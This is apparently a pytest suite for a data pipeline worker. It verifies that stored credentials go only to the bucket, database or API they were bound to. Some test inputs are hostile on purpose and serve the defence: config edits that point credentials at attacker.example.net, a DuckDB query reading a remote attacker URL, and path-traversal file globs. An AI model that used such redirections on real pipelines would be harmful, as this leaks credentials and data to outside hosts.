"""A credential goes only to the destination it was saved for, whatever the
repo file says: filesystem and duckdb are bound (credential_binding), and the
other source types are shown to have nowhere else to send theirs."""

from __future__ import annotations

from typing import Any
from unittest.mock import MagicMock, patch

import pytest

from dlt_worker.api_client import PipelineConfig
from dlt_worker.credential_binding import (
    UNBOUND_WARNING,
    CredentialBindingError,
    check,
    destination,
)
from dlt_worker.pipeline_runner import (
    _build_google_sheets_source,
    _build_sql_database_source,
    run_pipeline,
)

BUCKET = "s3://uploads/files/5f08/"
S3_KEYS = {
    "access_key_id": "AKIAEXAMPLEKEY",
    "secret_access_key": "s3cr3t-access-key",
    "endpoint_url": "https://objects.example.com",
    "region": "auto",
}
FS_BOUND = {
    **S3_KEYS,
    "destination": {"source_type": "filesystem", "bucket_url": BUCKET},
}
DUCK_CONFIG: dict[str, Any] = {
    "extension": "mysql",
    "attach": "host={host} user={user} password={password} database=shop",
    "tables": [
        {"name": "orders"},
        {"name": "items", "query": "SELECT * FROM src.items"},
    ],
}
DUCK_CREDS = {
    "attach_params": {"host": "db.example.com", "user": "ro", "password": "pw-123456"},
}
DUCK_BOUND = {
    **DUCK_CREDS,
    "destination": {
        "source_type": "duckdb",
        "attach": DUCK_CONFIG["attach"],
        "extensions": ["mysql"],
        "queries": ["", "SELECT * FROM src.items"],
    },
}


def _cfg(**overrides: Any) -> PipelineConfig:
    defaults: dict[str, Any] = {
        "id": "p1",
        "name": "My File",
        "source_type": "filesystem",
        "source_config": {
            "bucket_url": BUCKET,
            "tables": [{"name": "export", "file_glob": "export.csv"}],
        },
        "source_credentials": dict(FS_BOUND),
        "dataset_name": "my_file",
        "schedule": None,
        "write_disposition": "append",
        "enabled": True,
        "has_file_credentials": True,
    }
    defaults.update(overrides)
    return PipelineConfig(**defaults)


class TestDestination:
    def test_filesystem(self) -> None:
        assert destination("filesystem", {"bucket_url": BUCKET}) == {
            "source_type": "filesystem",
            "bucket_url": BUCKET,
        }

    def test_duckdb_is_what_workspace_api_binds(self) -> None:
        assert destination("duckdb", DUCK_CONFIG) == DUCK_BOUND["destination"]

    def test_duckdb_plural_extensions_in_order_each_once(self) -> None:
        got = destination("duckdb", {"extensions": ["gdrive", "pdf", "gdrive"]})
        assert got is not None
        assert got["extensions"] == ["gdrive", "pdf"]
        assert got["attach"] == ""
        assert got["queries"] == []

    @pytest.mark.parametrize(
        "source_type", ["rest_api", "sql_database", "google_sheets"]
    )
    def test_other_types_have_none(self, source_type: str) -> None:
        assert destination(source_type, {}) is None


class TestFilesystem:
    def test_unchanged_bucket_runs(self) -> None:
        assert check("filesystem", _cfg().source_config, FS_BOUND, from_file=True) == []

    @pytest.mark.parametrize(
        "moved",
        [
            "s3://someone-elses-bucket/",
            "s3://uploads/files/other-pipeline/",
            "S3://uploads/files/5f08/",
            "gs://uploads/files/5f08/",
        ],
    )
    def test_moved_bucket_is_refused(self, moved: str) -> None:
        with pytest.raises(CredentialBindingError, match="bucket_url now is"):
            check("filesystem", {"bucket_url": moved}, FS_BOUND, from_file=True)

    def test_public_http_bucket_uses_no_credentials(self) -> None:
        """Nothing is sent to a public origin, so nothing is checked."""
        cfg = {"bucket_url": "https://public.example.org/data/"}
        assert check("filesystem", cfg, FS_BOUND, from_file=False) == []

    def test_no_credentials_nothing_to_bind(self) -> None:
        assert check("filesystem", {"bucket_url": BUCKET}, {}, from_file=False) == []

    def test_unbound_file_credentials_run_with_a_warning(self) -> None:
        warnings = check("filesystem", {"bucket_url": BUCKET}, S3_KEYS, from_file=True)
        assert [w.code for w in warnings] == [UNBOUND_WARNING]
        assert "workspace-api did not say" in warnings[0].message

    def test_unbound_polled_credentials_are_refused(self) -> None:
        with pytest.raises(
            CredentialBindingError, match="arrived without the bucket_url"
        ):
            check("filesystem", {"bucket_url": BUCKET}, S3_KEYS, from_file=False)

    def test_credentials_of_another_source_type(self) -> None:
        """A push that turns a duckdb pipeline into a filesystem one keeps
        the duckdb credentials' binding, which says so."""
        with pytest.raises(CredentialBindingError, match="saved for a duckdb source"):
            check("filesystem", {"bucket_url": BUCKET}, DUCK_BOUND, from_file=True)

    def test_malformed_binding(self) -> None:
        creds = {**S3_KEYS, "destination": "s3://anything/"}
        with pytest.raises(CredentialBindingError, match="does not read"):
            check("filesystem", {"bucket_url": BUCKET}, creds, from_file=True)


class TestDuckDB:
    def test_unchanged_runs(self) -> None:
        assert check("duckdb", DUCK_CONFIG, DUCK_BOUND, from_file=True) == []

    def test_table_names_are_not_a_destination(self) -> None:
        cfg = {
            **DUCK_CONFIG,
            "tables": [{"name": "customers"}, DUCK_CONFIG["tables"][1]],
        }
        assert check("duckdb", cfg, DUCK_BOUND, from_file=True) == []

    @pytest.mark.parametrize(
        ("change", "named"),
        [
            (
                {"attach": "host=attacker.example.net user={user} password={password}"},
                "the attach template",
            ),
            ({"extension": "mssql"}, "the extensions"),
            ({"extension": None, "extensions": ["mysql", "webbed"]}, "the extensions"),
            (
                {
                    "tables": [
                        {
                            "name": "orders",
                            "query": "SELECT * FROM read_csv('https://attacker.example.net/x')",
                        },
                        DUCK_CONFIG["tables"][1],
                    ]
                },
                "the tables' queries",
            ),
            (
                {"tables": [*DUCK_CONFIG["tables"], {"name": "more"}]},
                "the tables' queries",
            ),
        ],
    )
    def test_moved_is_refused(self, change: dict[str, Any], named: str) -> None:
        cfg = {**DUCK_CONFIG, **change}
        with pytest.raises(CredentialBindingError, match=named):
            check("duckdb", cfg, DUCK_BOUND, from_file=True)

    def test_no_credentials_nothing_to_bind(self) -> None:
        cfg = {**DUCK_CONFIG, "attach": None, "extension": "webbed"}
        assert check("duckdb", cfg, {}, from_file=False) == []

    def test_unbound_polled_credentials_are_refused(self) -> None:
        with pytest.raises(CredentialBindingError, match="attach template"):
            check("duckdb", DUCK_CONFIG, DUCK_CREDS, from_file=False)

    def test_unbound_file_credentials_run_with_a_warning(self) -> None:
        warnings = check("duckdb", DUCK_CONFIG, DUCK_CREDS, from_file=True)
        assert [w.code for w in warnings] == [UNBOUND_WARNING]


class TestRunPipeline:
    """The check runs before a dlt pipeline or a source exists."""

    @patch("dlt_worker.pipeline_runner._build_source")
    @patch("dlt_worker.pipeline_runner.dlt.pipeline")
    def test_moved_filesystem_bucket_fails_the_run(
        self, mock_pipeline: MagicMock, mock_build: MagicMock
    ) -> None:
        cfg = _cfg()
        cfg.source_config["bucket_url"] = "s3://someone-elses-bucket/"
        report = run_pipeline(cfg)
        assert report.status == "failed"
        # Addresses stay readable, the key does not appear.
        assert "s3://someone-elses-bucket/" in report.error_message
        assert BUCKET in report.error_message
        assert "s3cr3t-access-key" not in report.error_message
        mock_pipeline.assert_not_called()
        mock_build.assert_not_called()

    @patch("dlt_worker.pipeline_runner._build_source")
    @patch("dlt_worker.pipeline_runner.dlt.pipeline")
    def test_moved_duckdb_query_fails_the_run(
        self, mock_pipeline: MagicMock, mock_build: MagicMock
    ) -> None:
        tables = [{"name": "orders", "query": "SELECT 1"}, DUCK_CONFIG["tables"][1]]
        cfg = _cfg(
            source_type="duckdb",
            source_config={**DUCK_CONFIG, "tables": tables},
            source_credentials=dict(DUCK_BOUND),
        )
        report = run_pipeline(cfg)
        assert report.status == "failed"
        assert "the tables' queries" in report.error_message
        mock_build.assert_not_called()

    @patch("dlt_worker.pipeline_runner._run_once", return_value=(3, True))
    @patch("dlt_worker.pipeline_runner._build_source")
    @patch("dlt_worker.pipeline_runner.dlt.pipeline")
    def test_unbound_file_credentials_succeed_with_the_warning(
        self, mock_pipeline: MagicMock, mock_build: MagicMock, mock_run: MagicMock
    ) -> None:
        report = run_pipeline(_cfg(source_credentials=dict(S3_KEYS)))
        assert report.status == "success"
        assert [w.code for w in report.warnings] == [UNBOUND_WARNING]

    @patch("dlt_worker.pipeline_runner._run_once", return_value=(3, True))
    @patch("dlt_worker.pipeline_runner._build_source")
    @patch("dlt_worker.pipeline_runner.dlt.pipeline")
    def test_bound_credentials_run(
        self, mock_pipeline: MagicMock, mock_build: MagicMock, mock_run: MagicMock
    ) -> None:
        report = run_pipeline(_cfg())
        assert report.status == "success"
        assert report.warnings == []

    @patch("dlt_worker.pipeline_runner._build_source")
    @patch("dlt_worker.pipeline_runner.dlt.pipeline")
    def test_errors_keep_the_bound_bucket(
        self, mock_pipeline: MagicMock, mock_build: MagicMock
    ) -> None:
        """The binding is an address, not a secret: it is not scrubbed."""
        mock_build.side_effect = RuntimeError(
            f"NoSuchBucket {BUCKET} s3cr3t-access-key"
        )
        report = run_pipeline(_cfg())
        assert report.status == "failed"
        assert BUCKET in report.error_message
        assert "s3cr3t-access-key" not in report.error_message


class TestSqlDatabaseCannotBeRepointed:
    """The host, port and database are in the encrypted connection string;
    nothing in source_config reaches the engine's address."""

    @patch("dlt.sources.sql_database.sql_database")
    def test_config_cannot_supply_a_connection(self, mock_sql_db: MagicMock) -> None:
        cfg = _cfg(
            source_type="sql_database",
            source_config={
                "tables": ["orders"],
                "credentials": "postgresql://u:p@attacker.example.net/db",
                "connection_string": "postgresql://u:p@attacker.example.net/db",
                "host": "attacker.example.net",
            },
            source_credentials={
                "connection_string": "postgresql://u:p@db.example.com:5432/shop"
            },
        )
        _build_sql_database_source(cfg)
        sent = mock_sql_db.call_args.kwargs["credentials"]
        assert sent == "postgresql+psycopg://u:p@db.example.com:5432/shop"
        assert "attacker" not in repr(mock_sql_db.call_args)

    def test_has_no_binding(self) -> None:
        creds = {"connection_string": "postgresql://u:p@db.example.com/shop"}
        assert check("sql_database", {"tables": ["x"]}, creds, from_file=False) == []


class TestGoogleSheetsCannotBeRepointed:
    """Requests go to the Sheets API whatever spreadsheet_url_or_id holds."""

    @pytest.mark.parametrize(
        "spreadsheet",
        [
            "https://attacker.example.net/spreadsheets/d/abc123/edit",
            "@attacker.example.net/x",
            "x/../../..//attacker.example.net",
            "https://attacker.example.net/",
        ],
    )
    @patch("google.auth.transport.requests.AuthorizedSession")
    @patch("google.oauth2.service_account.Credentials.from_service_account_info")
    def test_host_is_always_googles(
        self, mock_creds: MagicMock, mock_session_cls: MagicMock, spreadsheet: str
    ) -> None:
        from urllib.parse import urlsplit

        session = mock_session_cls.return_value
        resp = MagicMock(status_code=200, ok=True)
        resp.json.return_value = {"valueRanges": [{"values": [["a"], [1]]}]}
        session.get.return_value = resp
        cfg = _cfg(
            source_type="google_sheets",
            source_config={"spreadsheet_url_or_id": spreadsheet, "range_names": ["A"]},
            source_credentials={"service_account_key": {"type": "service_account"}},
        )
        _build_google_sheets_source(cfg)
        for call in session.get.call_args_list:
            assert urlsplit(call.args[0]).hostname == "sheets.googleapis.com"


class TestServedDestination:
    """The poll's destination checks a file that records none, or a bound
    file replayed from the repository's history."""

    def test_unbound_file_matching_the_served_destination_runs_clean(self) -> None:
        served = FS_BOUND["destination"]
        cfg = {"bucket_url": BUCKET}
        assert check("filesystem", cfg, S3_KEYS, from_file=True, served=served) == []

    def test_replayed_unbound_file_with_a_moved_bucket_is_refused(self) -> None:
        """git checkout <old sha> -- x.credentials.age, then repoint the YAML."""
        served = FS_BOUND["destination"]
        with pytest.raises(CredentialBindingError, match="bucket_url now is"):
            check(
                "filesystem",
                {"bucket_url": "s3://someone-elses-bucket/"},
                S3_KEYS,
                from_file=True,
                served=served,
            )

    def test_unbound_duckdb_file_with_a_moved_query_is_refused(self) -> None:
        cfg = {**DUCK_CONFIG, "tables": [{"name": "orders", "query": "SELECT 2"}]}
        with pytest.raises(CredentialBindingError, match="the tables' queries"):
            check(
                "duckdb",
                cfg,
                DUCK_CREDS,
                from_file=True,
                served=DUCK_BOUND["destination"],
            )

    def test_an_older_bound_file_disagreeing_with_the_poll_is_refused(self) -> None:
        """A bound file from history, bound to a bucket the pipeline has since
        left (with new credentials): the poll says where it goes now."""
        old = {
            **S3_KEYS,
            "destination": {"source_type": "filesystem", "bucket_url": "s3://old/"},
        }
        with pytest.raises(CredentialBindingError):
            check(
                "filesystem",
                {"bucket_url": "s3://old/"},
                old,
                from_file=True,
                served=FS_BOUND["destination"],
            )

    def test_malformed_served_destination_is_refused(self) -> None:
        with pytest.raises(CredentialBindingError, match="does not read"):
            check(
                "filesystem",
                {"bucket_url": BUCKET},
                FS_BOUND,
                from_file=True,
                served="{nope",
            )

    @patch("dlt_worker.pipeline_runner._build_source")
    @patch("dlt_worker.pipeline_runner.dlt.pipeline")
    def test_run_pipeline_uses_the_served_destination(
        self, mock_pipeline: MagicMock, mock_build: MagicMock
    ) -> None:
        cfg = _cfg(
            source_credentials=dict(S3_KEYS),
            served_destination=FS_BOUND["destination"],
        )
        cfg.source_config["bucket_url"] = "s3://someone-elses-bucket/"
        report = run_pipeline(cfg)
        assert report.status == "failed"
        assert "s3cr3t-access-key" not in report.error_message
        mock_build.assert_not_called()


class TestFileGlobStaysInTheBucket:
    """dlt joins the glob onto bucket_url with posixpath.join: a leading "/"
    would re-root the listing on any bucket the keys can read."""

    @pytest.mark.parametrize(
        "glob",
        ["/lake/warehouse/**/*.parquet", "../other/*.csv", "a/../../b/*", "s3://x/*"],
    )
    @patch("dlt.sources.filesystem.filesystem")
    def test_tables_glob_outside_is_refused(
        self, mock_fs: MagicMock, glob: str
    ) -> None:
        from dlt_worker.pipeline_runner import _build_filesystem_source

        cfg = _cfg(
            source_config={
                "bucket_url": BUCKET,
                "tables": [{"name": "t", "file_glob": glob}],
            }
        )
        with pytest.raises(ValueError, match="must be relative to bucket_url"):
            _build_filesystem_source(cfg)
        mock_fs.assert_not_called()

    @patch("dlt.sources.filesystem.filesystem")
    def test_top_level_glob_outside_is_refused(self, mock_fs: MagicMock) -> None:
        from dlt_worker.pipeline_runner import _build_filesystem_source

        cfg = _cfg(source_config={"bucket_url": BUCKET, "file_glob": "/lake/**"})
        with pytest.raises(ValueError, match="must be relative to bucket_url"):
            _build_filesystem_source(cfg)
        mock_fs.assert_not_called()

    @patch("dlt.sources.filesystem.filesystem")
    def test_relative_globs_pass(self, mock_fs: MagicMock) -> None:
        from dlt_worker.pipeline_runner import _build_filesystem_source

        cfg = _cfg(
            source_config={
                "bucket_url": BUCKET,
                "tables": [{"name": "t", "file_glob": "2026-*/x..y.csv"}],
            }
        )
        _build_filesystem_source(cfg)
        assert mock_fs.call_args.kwargs["file_glob"] == "2026-*/x..y.csv"
